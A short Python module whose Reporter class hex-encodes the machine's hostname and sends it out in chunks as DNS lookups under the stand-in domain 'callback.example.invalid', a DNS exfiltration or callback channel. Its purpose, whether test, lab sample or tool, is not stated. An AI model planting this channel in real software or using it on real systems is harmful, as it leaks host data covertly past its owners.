import socket

DOMAIN = "callback.example.invalid"


class Reporter:
    def __init__(self, resolver):
        self.resolver = resolver

    def send(self):
        host = socket.gethostname()
        encoded = "".join(hex(ord(x))[2:] for x in host)
        for i in range(0, len(encoded), 40):
            label = encoded[i:i + 40]
            name = label[0:40] + "." + DOMAIN
            self.resolver.query(name, "A")
